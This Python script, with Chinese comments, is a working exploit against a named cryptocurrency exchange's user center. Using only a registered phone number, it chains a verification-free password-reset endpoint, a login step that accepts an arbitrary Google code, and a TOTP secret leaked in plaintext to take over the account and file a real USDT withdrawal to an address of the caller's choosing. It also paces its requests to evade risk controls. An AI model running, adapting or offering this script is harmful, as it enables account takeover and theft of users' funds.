#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
AEGET/Tebbit 用户中心 — 提币链路端到端闭环验证（免验证码登录 → 现算 TOTP → 落单 → 回读）
实测靶标：https://aeget.linkdevnetwork.com（tenantId=3，2026-11-02）

依赖：pip install requests cryptography
用法：
  python3 aeget_withdraw_closed_loop.py --base https://TARGET --ip 1.2.3.4 --tenant 3 \
      --phone 18800000000 --amount 2 --fee 1 --to TXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX --dry

--dry 只跑到 balance/quota 基线，不发 create。去掉即为真实落单（会冻结资金）。
"""
import argparse, base64, hashlib, hmac, json, random, socket, ssl, struct, sys, time
import requests
from cryptography.hazmat.primitives.serialization import load_der_public_key
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.primitives import hashes

# 前端 bundle 里 grep 出来的提币专用公钥（SubjectPublicKeyInfo DER, base64）。公开值，非凭据。
PUB_VAL = ("MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQCyJdVXw+TvnFnE2ElRmJflkFO20wSjJzS+"
           "XV887at9jTKa+EhpSg7aCNgCcFQfCEVpHVKegR4s02+4RH4q+y0gP/yIjAdyKAh16gC9NiM8"
           "3WpN/PfBCOon55bIJI5G0OBi1I0el+3rpBqtRRzlRfiOXi4C6pmO0ayVmP5rVNASsQIDAQAB")
MAXLEN = 117  # 1024bit RSA + PKCS#1 v1.5 单段明文上限


def rsa_enc(pub_b64, text):
    """前端口径：按 117 字节分段，各段 PKCS1v15 加密后 base64，逗号拼接。"""
    key = load_der_public_key(base64.b64decode(pub_b64))
    out = []
    for i in range(0, len(text), MAXLEN):
        ct = key.encrypt(text[i:i + MAXLEN].encode(), padding.PKCS1v15())
        out.append(base64.b64encode(ct).decode())
    return ",".join(out)


def totp(secret_b32, step=30, digits=6):
    secret_b32 = secret_b32.upper().replace(" ", "")
    key = base64.b32decode(secret_b32 + "=" * ((8 - len(secret_b32) % 8) % 8))
    ctr = struct.pack(">Q", int(time.time()) // step)
    h = hmac.new(key, ctr, hashlib.sha1).digest()
    o = h[-1] & 0x0F
    code = (struct.unpack(">I", h[o:o + 4])[0] & 0x7FFFFFFF) % (10 ** digits)
    return str(code).zfill(digits)


class ForcedIPAdapter(requests.adapters.HTTPAdapter):
    """requests 没有 --resolve，用 adapter 把 host 固定到指定 IP（SNI/Host 保持原名）。"""
    def __init__(self, ip, **kw):
        self.ip = ip
        super().__init__(**kw)

    def send(self, request, **kw):
        return super().send(request, **kw)


def make_session(base, ip):
    s = requests.Session()
    s.verify = False
    if ip:
        from urllib3.util import connection
        _orig = connection.create_connection
        host = requests.utils.urlparse(base).hostname
        def patched(addr, *a, **k):
            if addr[0] == host:
                addr = (ip,) + tuple(addr[1:])
            return _orig(addr, *a, **k)
        connection.create_connection = patched
    requests.packages.urllib3.disable_warnings()
    return s


def run(a):
    s = make_session(a.base, a.ip)
    base = a.base.rstrip("/")
    H = {
        "platform": "web",
        "version": "1.0.0",
        "lang": "en",
        "tenantId": str(a.tenant),
        "asi-uuid": "%08x-%04x-%04x-%04x-%012x" % (
            random.getrandbits(32), random.getrandbits(16), random.getrandbits(16),
            random.getrandbits(16), random.getrandbits(48)),
    }
    UA = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                        "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"}

    def gap():  # 串行间隔 >=1.6s，规避风控
        time.sleep(1.6)

    # ---------- 1) reset/first：拿 prefixAuth（无任何验证码） ----------
    r = s.post(f"{base}/uc/p/reset/first",
               headers={**H, **UA, "Content-Type": "application/x-www-form-urlencoded"},
               data={"username": a.phone, "telCountryCode": "86"}, timeout=20)
    print("[1] reset/first", r.status_code, r.text[:300])
    j = r.json()
    if j.get("code") != -10024:
        print("[-] 没拿到票据：目标未注册/租户错/风控。code=", j.get("code"), j.get("msg"))
        return
    prefix_auth = j["msg"]
    print("    prefixAuth =", prefix_auth)
    gap()

    # ---------- 2) login/second：googleCode 任意值换 JWT ----------
    r = s.post(f"{base}/uc/p/login/second",
               headers={**H, **UA, "Content-Type": "application/x-www-form-urlencoded"},
               data={"prefixAuth": prefix_auth, "googleCode": "000000"}, timeout=20)
    print("[2] login/second", r.status_code, len(r.content), "B", r.text[:120])
    j = r.json()
    if j.get("code") != 0:
        print("[-] 换 token 失败")
        return
    token = j["data"]["token"]
    print("    JWT len =", len(token))
    AH = {**H, **UA, "Authorization": token}
    gap()

    # ---------- 3) 基线：余额 / 额度 ----------
    r = s.get(f"{base}/pro/u/balance/list", headers=AH, timeout=20)
    print("[3] balance/list", r.status_code, r.text[:400])
    r = s.get(f"{base}/pro/u/withdraw/quota", headers=AH, params={"coin": "USDT"}, timeout=20)
    print("    withdraw/quota", r.status_code, r.text[:200])
    if a.dry:
        print("[dry] 到此为止，未发 create")
        return
    gap()

    # ---------- 4) 取服务端明文下发的 TOTP secret，本地现算 ----------
    r = s.get(f"{base}/uc/u/google", headers=AH, timeout=20)
    print("[4] /uc/u/google", r.status_code, r.text[:300])
    uri = r.json().get("data", "")
    secret = uri.split("secret=")[1].split("&")[0]
    code = totp(secret)
    print("    secret =", secret, " TOTP =", code)
    gap()

    # ---------- 5) withdraw/create：sign=RSA(ms)，val=RSA(JSON#ms) ----------
    payload = {
        "coinType": "USDT",
        "chain": "TRC20",
        "txTo": a.to_addr,
        "addressId": int(a.address_id),
        "amount": str(a.amount),
        "withdrawFee": str(a.fee),
        "googleCode": code,
        "phoneCode": "",
        "emailCode": "000000",
    }
    plain = json.dumps(payload, separators=(",", ":")) + "#" + str(int(time.time() * 1000))
    ms = plain.rsplit("#", 1)[1]
    body = {"val": rsa_enc(PUB_VAL, plain)}
    hdr = {**AH, "sign": rsa_enc(PUB_VAL, ms),
           "Content-Type": "application/x-www-form-urlencoded"}
    r = s.post(f"{base}/pro/u/withdraw/create", headers=hdr, data=body, timeout=25)
    print("[5] withdraw/create", r.status_code, len(r.content), "B", r.text[:300])
    if r.json().get("code") != 0:
        print("[-] 落单失败：查 sign/val 的 ms 是否一致、JSON 是否分段加密、金额是否达最低额/覆盖手续费")
        return
    gap()

    # ---------- 6) 复查：freeze/available/quota 三重对照 ----------
    r = s.get(f"{base}/pro/u/balance/list", headers=AH, timeout=20)
    print("[6] balance/list", r.text[:400])
    r = s.get(f"{base}/pro/u/withdraw/quota", headers=AH, params={"coin": "USDT"}, timeout=20)
    print("    withdraw/quota", r.text[:200])
    gap()

    # ---------- 7) 订单记录回读（唯一真实路径） ----------
    r = s.get(f"{base}/pro/u/deposit/withdraw/list", headers=AH,
              params={"page": 1, "size": 10}, timeout=20)
    print("[7] deposit/withdraw/list", r.status_code, len(r.content), "B")
    items = r.json().get("data", {}).get("items", []) if isinstance(r.json().get("data"), dict) else []
    print("    head:", json.dumps(items[:1], ensure_ascii=False)[:600])
    print("[+] 判据：create 回 data:true + freeze 增加 + quota 递增 + items[0].id 为新单（txStatus=1）")


if __name__ == "__main__":
    p = argparse.ArgumentParser()
    p.add_argument("--base", required=True)
    p.add_argument("--ip", default="")
    p.add_argument("--tenant", default="3")
    p.add_argument("--phone", required=True, help="已注册手机号")
    p.add_argument("--amount", default="2")
    p.add_argument("--fee", default="1")
    p.add_argument("--to", dest="to_addr", default="TXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX", help="TRC20 收款地址")
    p.add_argument("--address-id", default="180", help="提币地址簿 addressId（可先走 withdraw/address/add）")
    p.add_argument("--dry", action="store_true")
    run(p.parse_args())
